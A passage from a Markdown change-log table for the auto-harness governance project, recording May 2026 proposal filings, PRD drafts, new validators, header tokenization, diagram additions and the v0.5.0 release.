from medium-high to high). `candidates.md` consolidates these into the existing "Brownfield catalog coverage" cluster (added by PR #49 from the YouBase batch) as a sub-grouping "From OpenEMR (PHP healthcare EHR)", paired with the existing "From YouBase (cryptographic-identity / personal-data-store)" sub-grouping — preserving the cluster as the home for both filings rather than competing headings. Filing-time observation: the OPPs were originally drafted as OPP-0008..0014 but renumbered to OPP-0011..0017 after discovering the YouBase branch had already claimed OPP-0008..0010 earlier the same day — the renumbering pattern echoes the OPP-0006 → OPP-0007 collision recorded in PR #36. | Brownfield consumer onboardings produce comprehensive gap analyses as a byproduct of the onboarding work — the agent cannot complete its task without surfacing the gaps. The OpenEMR session's gap analysis was already sized for upstream extraction (each numbered §G section mapped 1:1 to a candidate OPP). Bulk-filing all seven at once preserves the cross-references between them (e.g., OPP-0013's healthcare family references OPP-0014's polyglot pattern for its CCDA sub-module; OPP-0016's specialist skills layer on top of OPP-0013's broad `harness-healthcare`), which would fragment if each landed as a separate PR over days. Convergence with the YouBase OPPs (now on main as of PR #49) is structurally important: two independent consumer projects hitting the same "stacks catalog breadth" pattern within 24 hours justifies coordinated PRD work across the two filings rather than parallel single-project responses. None of the seven OPPs are proposed for acceptance in this PR — they enter as `proposed` candidates competing for maintainer prioritization against OPP-0006 (trust-tier-enforcement, in flight) and the public-launch quality-audit triage branches. | @unclenate | OPP-0011, OPP-0012, OPP-0013, OPP-0014, OPP-0015, OPP-0016, OPP-0017 |
| 2026-05-24 | Discovery | Filed three new OPPs as a coherent batch from the first non-trivial external brownfield onboarding pass (YouBase, 2026-05-24): **OPP-0008 — Stack Module for Plain Node-JavaScript (and Legacy CoffeeScript)**, **OPP-0009 — Data Module for Embedded Key-Value Stores (LevelDB-class)**, and **OPP-0010 — Domain Module for Cryptographic Identity (Non-Ethereum HD Wallets, Personal Data Stores)**. All three OPPs cite the same primary evidence — the YouBase onboarding assessment's Section 2 explicitly noted, for each of the three module families (stacks, data, domains), that "no catalog module fits" while the consumer's actual stack, data layer, and identity model were all unambiguous. Initial biases: OPP-0008 favors sibling modules (`stacks/node-javascript` + `stacks/coffeescript`, both zero-required-artifact like the existing `stacks/node-typescript` and `stacks/python`); OPP-0009 favors a server-vs-browser split (`data/embedded-key-value` covering LevelDB/LMDB/RocksDB/SQLite-as-KV/Bun-KV/Deno-KV plus `data/browser-storage` covering IndexedDB/localStorage/OPFS, both zero-required-artifact like `data/document-store`); OPP-0010 favors a narrow `domains/cryptographic-identity` orthogonal to `domains/web3` (deferring the broader "personal data store" product framing to a future OPP). All three deliberately ship with zero required artifacts in v1 to keep adoption friction minimal — promotion to required-artifact gates is explicitly deferred to v2 OPPs after real consumer contact. `candidates.md` gains a new cluster "Brownfield catalog coverage" carrying the three entries with explicit framing of the brownfield-discovery pattern. SUMMARY.md gains three new OPP entries. One architectural observation captured in `shared-observations.md`: *"Brownfield onboarding is the harness's highest-leverage catalog-gap discovery mechanism"* — generalizes the pattern that the first real external consumer to be put through the `harness-onboarding` skill immediately surfaced three structural catalog holes that the auto-harness self-dogfood (a Ruby + bash + markdown project) could never have surfaced, because the self-dogfood doesn't exercise the stacks/data/domains catalog at all. Status: all three OPPs `proposed`; Confidence: high. Same-day promotion to `exploring` and PRD drafts deferred — the OPP layer is the right surface for batch-filing discovery without committing to implementation order, and the three OPPs may not all be equally urgent. | This is the first time the `harness-onboarding` skill has been pointed at a real external brownfield consumer (YouBase: a 2016-era Node + CoffeeScript identity store, abandoned by its original company, fork held by the auto-harness maintainer). The skill worked as designed — produced a clean 5-section assessment, a valid lite manifest, and identified the three catalog gaps with explicit Open Questions. Filing the gaps back into auto-harness as OPPs is the discovery loop closing: brownfield-onboarding's first real exercise produces concrete additions to auto-harness's catalog. The single change-log row covers all three OPPs (rather than three rows) per the OPP-0007 precedent of treating a coherent batch as one Discovery entry; the cluster heading in `candidates.md` provides the per-OPP discoverability. The OPPs satisfy their own newly-tripped distillation companion rule by construction: the paired observation in `shared-observations.md` is substantive (generalizing brownfield-discovery as a class-of-trigger, with three concrete instances) rather than cargo-cult. No PRD pass yet — explicit choice to let the OPP layer carry the proposals without locking in implementation order; each OPP can promote to `exploring`+PRD independently when its priority surfaces. | @unclenate | OPP-0008, OPP-0009, OPP-0010 |
| 2026-05-24 | Scope | Promoted `OPP-0007 — Canonical-Position Artifact as Harness Primitive` from `proposed` to `exploring` (per established maintainer-priority cadence). Direction set on **a new lightweight overlay module** — `management/canonical-position` depending on `project-standard` — that adds one required artifact (`docs/canonical-position.md`) plus the citation companion rule plus the ratification flow. Drafted `PRD-0007 — Canonical-Position Artifact as Harness Primitive` as the paired design. PRD specifies v1 as eight FRs: (FR-001) new module; (FR-002) canonical-position template with adaptive section structure (5 required + 4 recommended sections by project shape); (FR-003) citation companion rule firing on strategy-shaped artifact edits, satisfied by either an existing citation or by canonical-position edit in the same PR; (FR-004) ratification companion rule firing on canonical-position edits, satisfied by a `docs/reviews/REVIEW-*.md` artifact; (FR-005) new review-artifact template (closes Observation C from the municipal-brain handoff); (FR-006) operating-principles § 9 additions codifying the three positive patterns from Observation E (change-log as commit-grouping spec; companion-rules discipline under load; salvage-before-archive + ARCHIVE-INDEX); (FR-007) catalog-count assertion bumps (modules_profiles 26→27, templates 56→58); (FR-008) documentation updates (SKILL.md, SUMMARY.md, discovery-to-composition rubric, templates README). PRD takes positions on all seven OPP open questions, including: new overlay module (not extending project-standard, not full-strategic-direction); file-path-only citation at v1 (commit-SHA pinning deferred); operating-principles and canonical-position are complementary distinct surfaces; full-document versioning (not per-section); module is opt-in (not required for all project-standard consumers); greenfield + opt-in for existing projects (no required migration). Bundled into v1: Observations C (review-artifact, because ratification depends on it) + E (operating-principles additions, cheap). Deferred to follow-up OPPs that will anchor on OPP-0007: Observation A (validator opt-out staleness — needs trust-tier from PRD-0006), B (opportunity-capture backlog re-audit — needs canonical-change-detection), D (discovery-intake canonical-SHA pinning — needs intake schema update). Acceptance criteria for OPP-0007 → `accepted`: PRD-0007 Accepted + FR-001..FR-008 merged + validators green + module reachable from `harness-onboarding` skill + at least one sample-project or consumer fixture demonstrating the flow. One process observation captured in `shared-observations.md`: *"Anchor-OPP-and-satellite-observations is a stronger filing shape than disconnected OPPs"* — generalizes the constellation-filing technique from the municipal-brain handoff as durable process learning. SUMMARY.md gains PRD-0007 entry; candidates.md OPP-0007 row bumped to `(exploring; PRD-0007 in flight, drafted 2026-05-24)`. | Same-day OPP→exploring+PRD draft preserves the maintainer-priority signal (per OPP-0004 cadence pattern). PRD scope-disciplined: bundle the review-artifact (Observation C) into v1 because the ratification rule it serves depends on it; defer the three deeper compositions (A, B, D) because each has substantive scope and prerequisite work. The constellation-filing observation (anchor + satellites) generalizes from OPP-0007's case to a process technique worth promoting if a second instance confirms it. Anticipated v0.7.0 release-marker (v0.6.0 is the trust-tier-enforcement implementation from PRD-0006). | @unclenate | PRD-0007, OPP-0007 |
| 2026-05-23 | Discovery | Filed `OPP-0007 — Canonical-Position Artifact as Harness Primitive` (renumbered from in-flight OPP-0006 after PR #46 took the OPP-0006 slot for trust-tier-enforcement; original PR #36 rebased on current main and renumbered as part of this PR). Appended five sibling observations to `docs/knowledge/shared-observations.md`, all derived from a multi-day reconciliation in `municipal-brain` (commit `redacted`). OPP-0007 proposes the canonical-position artifact as a first-class harness primitive — a required artifact of a management profile (placement to be decided at PRD pass: new module vs. extension to `project-standard` vs. lightweight overlay), with a companion-rule contract that every strategy / product / GTM / partnership artifact cites it and that it can be revised only via a ratified update. Identified as the highest-leverage single addition the harness can make against the failure class observed in `municipal-brain` (a dozen planning documents disagreeing on the platform thesis, wedge, pricing, and funding posture — root-caused by MB-REV-003 to *"there has never been a single canonical position document"*). The five sibling observations identify dependent gaps the canonical-position artifact unlocks: (A) validator opt-out has no staleness pressure; (B) opportunity-capture has no backlog-reconciliation trigger when canonical direction changes; (C) no formal review/reconciliation artifact type — the ad-hoc one proved high-value; (D) discovery-intake treats intake as one-shot; canonical-direction-changed → intake-stale path is missing; (E) three positive patterns from heavy-load reconciliation worth promoting to harness conventions — change-log as commit-grouping spec, companion-rules discipline holding under load, salvage-before-archive + ARCHIVE-INDEX. `candidates.md` updated with new cluster "Canonical direction & strategic alignment" carrying OPP-0007. SUMMARY.md gains OPP-0007 entry. The PR satisfies the cycle-end distillation companion rule by construction. | PR #36 was filed 2026-05-23 early UTC by the maintainer in parallel with the audit/Wave-1-through-3 trajectory but using OPP-0006 — the slot subsequently taken by PR #46 (trust-tier-enforcement). The substance of PR #36 is high-value field evidence (the canonical-position artifact gap is a genuine architectural concern I missed in my audit; the five sibling observations connect to multiple in-flight gaps including the trust-tier validator overrides and opportunity-capture). Rather than lose the work, the PR was rebased onto current main and renumbered OPP-0006 → OPP-0007, then merged into the session's trajectory. Sequencing-mistake observation worth noting: when filing new OPPs, check for in-flight PRs with conflicting numbers before assigning a number. | @unclenate | OPP-0007 |
| 2026-05-23 | Documentation | Wave 3-D — three new architecture diagrams added to `docs/architecture/diagrams.md`, diagram count bumped 6→9. The new diagrams cover patterns identified in the recent observation cycle as not yet visualized: **Diagram 7 — Paired Mechanism Dynamic** (showing how two pieces of machinery encoding the same concern catch each other's bugs; covers the PR #34 hook+rule case, PR #38 templates+validator case, PR #41 validator+own-state case as instances of one pattern; includes specialization "machinery that asserts against state-including-itself"). **Diagram 8 — OPP → PRD Design-Pressure Cascade** (shows the *epistemic* transitions distinct from Diagram 4's status transitions — what each document-pass forces commitment to that prior passes elided; confirmed across OPP-0004→PRD, OPP-0005→PRD, OPP-0006→PRD cycles). **Diagram 9 — Catalog-Counts Assertion Flow** (visualizes how `validate-catalog-counts.sh` works: canonical recipes → assertion table → extract → normalize → compare → pass/fail; documents the design choices "recipes inline" and "assertions inline" per operating-principles § 8). All three diagrams use the same Mermaid + pass/fail color-coding convention as the original six; intro table at top updated from "Six diagrams" to "Nine diagrams". Back cover SVG `diagrams` count bumped 6→9 with descriptive list expanded ("paired-mechanism · OPP/PRD pressure · catalog-counts" appended). `validate-catalog-counts.sh` caught the 6→9 drift on first run after the diagrams were added (the cover-back.svg assertion site) and exited 1 until the cover was updated — exact same self-stabilization dynamic the diagram 7 itself describes. | The 2026-05-23 audit + the diagrams-refresh request explicitly named: (a) several patterns from recent observations not currently diagrammed (self-stabilization, OPP→PRD design-pressure cascade, paired-mechanism dynamic, catalog-counts validator's assertion-table flow); (b) need for the diagrams document to stay current as Wave 2/3 work added artifacts. This PR addresses both. Trust-tier-enforcement diagram (item #4 from the request) deferred until PRD-0006 implementation lands (the diagram would visualize what doesn't exist yet); Wave-2-docs-process flowcharts (item #5) and dedicated catalog-count sub-flow diagram (item #6 in the request — implemented as Diagram 9) covered here. Self-stabilization pattern (item #1) and paired-mechanism dynamic (item #3) collapsed into one diagram (Diagram 7) since they're a parent-child shape. Diagram 8 is the OPP→PRD cascade (item #2). Three new diagrams gives substantial coverage of the patterns from the recent session's observation cycle without ballooning to one-per-pattern. | @unclenate | — |
| 2026-05-23 | Scope | Filed `OPP-0006 — Trust-Tier Enforcement (Doctrine → Machinery)` and promoted `proposed → exploring` same-day per established cadence. Drafted `PRD-0006 — Trust-Tier Enforcement — Making Doctrine Machine-Checkable` as the paired design. Closes the highest-priority gap from the 2026-05-23 audit and the *"Doctrine in prose without enforcement in code is a recurring harness gap pattern"* observation. OPP enumerates five design options (A-E); initial bias **Option E (Hybrid)** — optional `tier` field on `module.yaml` + `sensitivePaths` pattern inference + new `validate-trust-tier.sh` validator + dogfood declarations on auto-harness's own modules. Backward compatibility preserved (additive schema; legacy modules pass via inference). PRD takes positions on all six OPP open questions: module-level tier (not per-rule), optional with inference fallback (not required), both inference + declaration with declaration winning, no transitive propagation in v1, PR-boundary enforcement only (not session-level), PR template checkboxes kept manual in v1. PRD specifies seven FRs: schema, inference table, validator script, kernel/CI/skill wiring, dogfood declarations on active modules, documentation updates (trust-model.md "Enforcement" section, threat-model.md A5 mitigation move), catalog-counts assertion bump (validators 8→9). Explicit non-goals: session-level enforcement, required `tier` field, PR-template auto-fill, tier-tagged commits, transitive propagation, cross-client allowlist reconciliation, per-rule tier. Acceptance criteria for OPP-0006 → `accepted`: PRD Accepted + FR-001..FR-007 merged + self-dogfood + CI green + threat-model.md A5 mitigation list updated. One paired architectural observation captured in `shared-observations.md`: *"Inference-with-declaration-override is the right shape for opt-in governance enforcement"* — generalizes the design shape across three instances (catalog-counts, header hygiene, trust-tier) and proposes applying it to remaining audit findings (knowledge curation, consumer module operations). Implementation deferred to a follow-up PR (the v0.6.0 release-marker). | OPP-0006 is the most strategically important Wave 3 item per the audit's framing. Same-day OPP→exploring+PRD draft preserves maintainer-priority signal (per OPP-0004 cadence pattern); implementation deferred for proper alignment given the scope (multiple FRs, schema change, new validator, dogfood pass across all active modules, documentation updates). PRD scope-disciplined: opt-in additive schema (avoids breaking change), inference as fallback coverage, PR-boundary enforcement (session-level deferred). The observation captures a pattern that's now visible across three independent design decisions and recommends applying it to the remaining audit findings. | @unclenate | PRD-0006, OPP-0006 |
| 2026-05-23 | Governance | Wave 3-B of audit trajectory — three small deliverables addressing quality + ergonomics gaps. (1) **Sample-project CI validation**: new `sample-projects` job in `.github/workflows/harness.yml` runs `validate-manifest` + `validate-module-graph` + `validate-required-artifacts` + `validate-agent-pack` against each of the 5 samples on every PR / push. Closes the "samples have no validation CI" finding from the 2026-05-23 audit. Placeholders + companion-rules deliberately skipped per documented rationale (samples include pedagogical token mentions; companions is PR-diff-based and meaningless against static samples). Two samples (`node-web-saas-postgres`, `submodule-consumer`) were missing `docs/project/revision-tracker.md`; created from template with filled illustrative findings. (2) **Consumer CI templates**: new `platform/templates/ci/` directory with `github-actions.yml`, `gitlab-ci.yml`, and a `README.md` documenting the templates' contract, customization points, and the companion-rule caveat. Templates use tokenized headers so they ship through the existing `set-consumer-headers.sh` flow. Closes the "no CI templates for consumers" finding. (3) **Knowledge query helper**: new `platform/bootstrap/query-observations.sh` — pure-bash + ripgrep filter for `docs/knowledge/shared-observations.md` by severity / topic / date / full-vs-compact view. Closes the v1 of the "knowledge management is write-only" gap (per the 2026-05-23 audit's #3 critical finding; the deeper curation workflow remains future work). Self-test: running `query-observations.sh --severity=architectural` returns 11 entries cleanly. Both new scripts are Bash 3.2 compatible and shellcheck-clean. SUMMARY.md gains two new sections under Validator Reference: Bootstrap Tools (registers all 5 bootstrap scripts including the new query helper) and CI Templates (registers the new consumer-facing CI starter pack). | All three deliverables were identified by the 2026-05-23 audit as small/quality-of-life Wave 3 items. Bundled per established preference. The catalog-counts validator from PR #41 was again the load-bearing safety net — adding `query-observations.sh` as a new bootstrap script doesn't change the validator-script count, so no count drift; but the CI workflow file gained a new step, which is unvalidated text but reviewed manually. Sample-CI deliberately scoped narrower than the harness-self-validation chain to ship in this PR without expanding to a full sample-cleanup pass; comprehensive sample placeholder cleanup is deferred as separate work. | @unclenate | — |
| 2026-05-23 | Release | First tagged release: `v0.5.0`. CHANGELOG.md restructured — the long-standing `[Unreleased]` section's accumulated content (post-2026-05-18 work through Wave 2 of the audit trajectory) consolidated into a new `## [v0.5.0] — 2026-05-23` section structured per the [Keep a Changelog](https://keepachangelog.com/) convention (Added / Changed / Fixed / Architectural observations / Known limitations / Upgrade notes). `[Unreleased]` is now empty at the top of the file. Cover SVGs (`docs/_assets/cover-front.svg`, `cover-back.svg`) bumped from placeholder `v1.0` to actual `v0.5`. Git tag `v0.5.0` to be created on the merge commit per the release operational process documented in `platform/workflow/release-and-versioning.md` (PR #43, Wave 2). GitHub release also follows. | First-tag is foundational: every Wave 3 deliverable downstream (trust-tier enforcement, knowledge tooling, sample CI) needs a versioned target. The release-and-versioning.md policy from Wave 2 defined the semver interpretation; this PR exercises it for the first time. v0.5.0 chosen (not v0.1.0 / v1.0.0) because: (a) the project has accumulated substantial machinery and is materially more than v0.1; (b) the trust-tier enforcement gap (audit's #1 critical finding) is a deliberate scope item before v1.0, so we are firmly pre-1.0; (c) v0.5.0 leaves room for v0.6/v0.7/v0.8/v0.9 incremental releases on the path to v1.0 without immediate pressure to claim 1.0 prematurely. No breaking changes; consumers pinned to commit hashes can move to `v0.5.0` cleanly per the upgrade-notes section. | @unclenate | — |
| 2026-05-23 | Documentation | Wave 2 of audit-driven documentation expansion. Five new authoritative docs filling workflow coverage gaps identified by the 2026-05-23 audit: (1) `platform/workflow/extending-the-harness.md` — module / validator / skill / template / agent-pack author guide for contributors and consumer-organizations extending the harness; explains where each lives, what schemas they follow, what catalog updates they trigger. (2) `platform/workflow/modify-composition-mid-project.md` — operational guide for adding / removing / changing modules in an active manifest, including a sunset section for projects ending harness adoption. Closes the gap where bootstrap covered initial adoption and maintenance covered upstream pulls but nothing covered re-composition. (3) `platform/workflow/incident-response.md` — five-phase operational workflow (stabilize → investigate → document → distill → close) using the existing `incident.md` template; codifies blameless postmortem discipline and the distillation bridge from incidents to operating-principles. (4) `platform/workflow/release-and-versioning.md` — semver policy specific to the harness, pre-1.0 rules, release operational process (CHANGELOG.md structure, git tag procedure, GitHub release flow), deprecation policy, yank semantics, sub-artifact versioning. Sets up Wave 3 work (first version tag) by defining the policy first. (5) `docs/threat-model.md` — companion to SECURITY.md covering asset inventory, five adversary models (curious consumer, malicious contributor, compromised maintainer, adversarial regex input, compromised AI agent), specific attack surfaces (workflow injection, template content, validator scripts, submodule attacks), mitigations in place, and mitigations not yet deployed (with cross-link to OPP candidates). SUMMARY.md TOC reorganized: Day-to-Day Workflows gains cycle-end-distillation + modify-composition + incident-response + multi-agent-tool-coordination rows; Maintenance & Operations gains release-and-versioning; new "Contributing & Extension" section added with extending-the-harness + threat-model. Workflow count bumped 14→18 across all 4 documented assertion sites (caught immediately by `validate-catalog-counts.sh`, fixed in same PR). | Wave 2 of the 2026-05-23 audit trajectory. The audit identified five workflow / capability gaps that were documentation-shaped (vs. machinery-shaped, which is Wave 3). Each new doc closes a specific gap: extending-the-harness for contributor onboarding; modify-composition for the missing operational case between initial adoption and upstream maintenance; incident-response for the gap between SECURITY.md (disclosure) and operational reality; release-and-versioning for the *no-versions-exist* finding; threat-model for the *disclosure-without-threat-modeling* finding. Bundled as one PR per established preference. The catalog-counts validator from PR #41 was the load-bearing safety net: it caught the workflow count drift caused by adding three new docs to `platform/workflow/`, preventing the same class of bug the validator was built to close. | @unclenate | — |
| 2026-05-23 | Documentation | Wave 1 of audit-driven documentation drift closure. (1) `SUMMARY.md` gains nine previously-missing governance artifacts (ADR-0009/0010/0011/0012, PRD-0001/0002/0004/0005, OPP-0004/0005) plus a new "Product Requirements Documents" section between ADR and Opportunity sections; the candidates index also gets a TOC entry. All recent work (PRs #29-#41) is now discoverable from GitBook's table of contents. (2) `README.md` validator count corrected at three call sites (line 97 "seven shell scripts" → "eight"; line 348 "Seven validators" → "Eight"; the validators table gains a new row for `validate-catalog-counts.sh`). (3) `README.md` Reference section gains an entry for `docs/architecture/diagrams.md` with a one-line description naming the six diagrams — closes the gap where the architecture diagrams were reachable only from SUMMARY.md, not from the canonical README entry-point. (4) `validate-catalog-counts.sh` extended with `normalize_count()` for English-number-word forms (one through twenty) plus four new assertions covering README prose word-form claims and the skills-and-agents.md word-form claim. Validator now passes 23 assertions (was 19). One paired observation captured: "Doctrine in prose without enforcement in code is a recurring harness gap pattern" — generalizes the audit's finding across trust-tier enforcement, versioning, knowledge curation, and consumer module operations into a single durable insight. | Quality + capability audit (2026-05-23, this session) identified the drift; this PR closes the documentation drift portion in one bundled commit. Audit pattern: two parallel exploration agents enumerated documentation gaps and missing capabilities; both agents independently surfaced the SUMMARY.md missing-entries issue and the README validator-count drift. Wave 1 is the small/immediate set (~30 min) that unblocks reader discoverability of recent work; Waves 2 and 3 (workflow docs, foundational machinery) follow in subsequent PRs. The observation paired with this PR isn't strictly required by any rule (no trigger paths in diff), but the audit produced a durable architectural insight worth capturing per the workflow doc's recommendation to distill substantive learning even outside trigger boundaries. | @unclenate | — |
| 2026-05-23 | Governance | New `validate-catalog-counts.sh` validator + wired into kernel + CI. Closes the drift class identified in `shared-observations.md` (2026-05-22): *"Each new artifact asserting a catalog count is a new place that fact can drift."* The validator runs inline recipes (`find platform/profiles -name module.yaml \| wc -l`, etc.) to compute canonical counts for seven metrics (modules_profiles, modules_all, validators, skills, templates, workflows, diagrams), then iterates a 19-row assertion table mapping `(file, regex, count-key)` triples to documented claim sites across `platform/reference/how-to-read.md`, `docs/architecture/diagrams.md`, and `docs/_assets/cover-back.svg`. Each documented claim's number is extracted and compared to canonical; drift produces a clear `file: claims N but canonical is M` error and exits 1. Adding the validator bumped `validators` count 7→8, which the validator's own first run caught at four call sites (entry-point prose, ASCII art, diagram-1 label, back cover) — proving the self-stabilization claim by construction. Wired into `kernel/base` module.yaml validators list, into the CI workflow as a new "Validate catalog counts" step between doc-references and companions, and documented in the `harness-governance` SKILL validator chain + signature-notes section. When a new doc cites a catalog count, append a row to the script's `ASSERTIONS` table to keep the drift class closed. | Captured in `shared-observations.md` (PR #39) as a recommendation; OPP-0005's "two classes of token" lesson generalized: text-representation artifacts asserting the same fact must be kept in sync or they decay. Pure structural fix — no human discipline required at PR time once landed. Self-stabilization confirmed (this PR's own validator-count bump exercised the validator on its first run, which caught the doc drift the bump itself created — same dynamic as PR #34's hook adapter catching the rule's regex-scope bug). | @unclenate | — |
| 2026-05-23 | Governance | Promoted "Prefer Text Representations" to `docs/operating-principles.md` as new § 8. The principle codifies an existing pattern in the harness — YAML modules, Bash validators, Markdown SKILL files, Mermaid diagrams, SVG covers, etc. all chose text over binary on independent design pressure; § 8 names the pattern as durable doctrine. Section enumerates the five reasons (versionable, toolchain-free, CI-friendly, diffable, future-proof), an applied-vs-rejected table covering eight surfaces, three legitimate exception classes (photography/illustration; downstream render targets; round-trip-required binaries), and the test question for new artifacts: *"can this be expressed as text without losing essential meaning?"* Header `Last updated` bumped to reflect the § 8 addition. | The pattern accumulated enough instances (YAML manifests + Bash validators + Markdown docs + Mermaid diagrams + SVG covers) across enough independent design decisions that it qualifies as a durable how-this-project-works truth per the operating-principles bar ("true regardless of who is doing the work, what they are working on, and when"). Naming it explicitly turns an implicit convention into a citable design constraint — future contributors and consumers can point at § 8 when arguing against a binary artifact addition. Cheap-satisfier discipline (ADR-0010) applies: no new ADR/PRD spawned because this is synthesis-of-existing-pattern rather than a new design decision; change-log entry is the appropriate weight. | @unclenate | — |
| 2026-05-22 | Documentation | Documentation visualization + QA pass. (1) New `docs/architecture/diagrams.md` central hub with six Mermaid diagrams covering composition, trust-tier decision flow, companion-rule firing (trigger → satisfier → CI gate), opportunity-to-decision lifecycle, distillation-trigger composition (active hook + passive rule), and consumer adoption end-to-end. Each diagram has prose framing, color-coded states (pass/fail/blocked/escalation), and a "how it composes with the others" section at the bottom. (2) Six targeted embeds: HARNESS.md (overview pointer), `harness-governance` SKILL.md (trust-tier + companion-rule callouts), `cycle-end-distillation.md` (distillation diagram link), `opportunity-capture/README.md` (lifecycle diagram link), `submodule-integration.md` (consumer-adoption diagram link), SUMMARY.md (TOC entry in Concepts and Reference section). (3) QA pass fixing stale catalog counts in `platform/reference/how-to-read.md`: `55 templates → 56` in prose line; `(55 files) → (56 files)` and `(13 guides) → (14 guides)` in the authority-stack ASCII art. Module count `26` confirmed correct per the documented recipe (profile-only count, excluding core/agents). (4) Two cover SVGs at `docs/_assets/cover-front.svg` and `cover-back.svg` for GitBook PDF / print export — 1600×2400 (2:3) bold-typography + nested-rectangle composition motif; cream background, deep-slate accent; cleanly rescales to US Letter / A4 / trade. Self-documenting `docs/_assets/README.md` covers the palette, style intent, GitBook integration notes, and the SVG-over-PNG rationale. (5) One paired architectural observation: "Each new artifact asserting a catalog count is a new place that fact can drift" — captures the maintenance cost added by the new diagrams + back cover both restating the same catalog counts; recommends an eventual `validate-catalog-counts.sh` validator while documenting the human-discipline workaround in the meantime. | Visual + cross-reference communication asked for to support team-member onboarding, repo-user comprehension, and GitBook PDF/print exports. Six diagrams chosen to cover the system's six conceptually distinct slices (composition / authority / enforcement / lifecycle / distillation / adoption) — fewer would have left gaps, more would have produced redundancy. Mermaid chosen over external SVG/PNG because it's text-based (versionable, diffable, no toolchain), GitBook renders it natively, and editing happens in the same file as the prose context. SVG covers chosen over raster (PNG/JPG) for the same versionability + scale-without-pixellation reasons; rsvg-convert instructions documented for downstream tools that need raster. QA pass deliberately minimal — only true stale-count claims fixed, no retroactive edits to historical ADRs/PRDs/release-intent records (those are temporal snapshots, not auto-updating catalogs). | @unclenate | — |
| 2026-05-22 | Governance | PRD-0005 v1 fully shipped + OPP-0005 promoted `exploring` → `accepted`. Five FRs landed: (FR-001) 61 template files under `platform/templates/**` had their literal SPDX/copyright headers replaced with token forms (`YEAR`, `OWNER_NAME`, `OWNER_EMAIL`, `SPDX_LICENSE` in `[[…]]` brackets); the `Part of auto-harness` provenance line dropped (consumer copies shouldn't claim derivation). All 61 templates had byte-identical headers pre-change so the transformation was a single mechanical pass. (FR-002) New `platform/bootstrap/set-consumer-headers.sh` (250 lines, pure bash, shellcheck-clean) — interactive prompts by default with TTY auto-detection; flag-driven for CI / scripted use; reads / writes `.harness-headers.yaml` project-local config so subsequent template scaffolds auto-fill; supports `--dry-run`, `--files=path1,...`, `--scan=DIR`; portable BSD/GNU sed in-place edit with backup-suffix pattern; basic email-shape validation. (FR-003) 78 sample-project files (70 markdown, 5 yaml, 3 shell) gained a leading re-attribution marker comment block (per-extension comment style — HTML for md, `#` for sh/yaml) explaining that derivative copies must re-attribute via the bootstrap helper. Existing SPDX block preserved (sample-projects are worked examples authored by the maintainer). (FR-004) Two-occurrence attribution drift in `platform/bootstrap/add-license-headers.sh` fixed (line 2 header + line 64 `AUTHOR=` variable — one more than the OPP flagged; the audit's original recommendation 2026-05-18 to add a CI guard remains future work). (FR-005) `platform/bootstrap/README.md` gained "Setting consumer project headers" section + new tool-table row + cross-link to the helper; `platform/templates/README.md` gained the "two classes of token" callout documenting the project-wide-vs-per-record distinction the bootstrap helper enforces. Architectural observation captured: "Header-token classes split cleanly along project-wide vs. per-record axis" — generalizes the design pressure from PRD-0005 v1 to future tokenized surfaces. PRD-0005 status Proposed → Accepted; OPP-0005 status exploring → accepted; candidates.md row reflects full v1 shipped. | OPP-0005 acceptance criteria 1-4 all met — PRD Accepted, FRs all merged, auto-harness self-dogfoods (the 61 tokenized templates pass validation via existing `platform/**` exemption in `.placeholder-ignore`), end-to-end smoke test verified (template → cp → `set-consumer-headers.sh` → filled output). v1 deliberately scoped to forward-fix templates and ship the bootstrap helper; consumer-migration tool for already-inherited bad headers deferred to follow-up per PRD § Future Work, with manual remediation pattern documented in the v1 PR. PRD-design pressure surfaced the project-wide-vs-per-record token-class distinction that wasn't visible at OPP time — captured as durable architectural learning. Closes OPP-0005 v1. | @unclenate | PRD-0005, OPP-0005 |
| 2026-05-22 | Scope | Promoted `OPP-0005 — Consumer Header Hygiene` from `proposed` to `exploring` (same-day flip after filing) with Disposition populated: direction set on **Option A + Option B** from the four candidates — tokenize template headers so the existing `validate-placeholders.sh` machinery gates new files, plus a small consumer-facing bootstrap helper to fill tokens project-wide. Option C (full `management/header-hygiene` module) deferred as premature primitive-creation; Option D (strip headers entirely) declined because templates lose pedagogical value. Sample-projects retain attribution but gain re-attribution markers. Drafted `PRD-0005 — Consumer Header Hygiene — Stop Template Attribution Leakage` as the paired design. PRD specifies v1 as five coordinated pieces: (FR-001) tokenize every header block under `platform/templates/**` with uppercase token forms that match the existing placeholder validator's regex; (FR-002) ship `platform/bootstrap/set-consumer-headers.sh` — interactive + flag-driven helper that writes a project-local config (`.harness-headers.yaml`) and substitutes tokens across template-derived files; (FR-003) add re-attribution leading-comment markers to every sample-project file (sample-projects are worked examples, not scaffolding sources); (FR-004) fix one-line internal drift in `platform/bootstrap/add-license-headers.sh` line 2 (work email → personal email per the project's own attribution rule); (FR-005) document the consumer onboarding flow in `platform/bootstrap/README.md` and add a tokenization note to `platform/templates/README.md`. PRD takes positions on all six OPP-0005 open questions, including: tokenize SPDX (not just copyright + email) because consumer licensing is genuinely their choice; config-file over per-prompt because lower friction and regeneratable; script in `platform/bootstrap/` rather than a new module because header hygiene is a consumer-onboarding concern not a governance-policy concern. Explicit non-goals: consumer-migration tool for already-inherited bad headers (follow-up); `validate-headers.sh` post-hoc detector (token-validator gate at template-creation is the v1 floor); language coverage beyond the existing extension list. Acceptance criteria for OPP-0005 → `accepted`: PRD-0005 Accepted + FR-001..FR-005 merged + auto-harness self-dogfoods + one verified consumer / fixture bootstrap. Bumped OPP-0005 candidates.md entry `(proposed)` → `(exploring; PRD-0005 in flight, drafted 2026-05-22)`. One process observation captured in `shared-observations.md`: "PRD drafts surface questions the originating OPP successfully elided — the OPP→PRD pipeline is a discipline, not a redundancy" — generalizing the pattern that document pairs apply different kinds of design pressure (sibling to PRD-0004's paired-mechanism finding, lifted from validator pairs to document pairs). | Same-day promotion preserves the maintainer-priority signal (per OPP-0004's "Maintainer 'I thought that was already happening' is the highest-signal gap-discovery pattern") and provides the structured surface to drive the implementation PR. PRD scope-disciplined to ride existing machinery wherever possible (cheap-satisfier discipline from ADR-0010 + file-boundary-as-precision from ADR-0012 both informing the design); deliberately resists module-creation and validator-creation in favor of composing primitives already in-tree. PRD design pressure surfaced three OPP-elided decisions (tokenize SPDX; config-driven; no new module) that only had defensible answers once the implementation surface was specified — observation captures that dynamic as durable process learning. | @unclenate | PRD-0005, OPP-0005 |
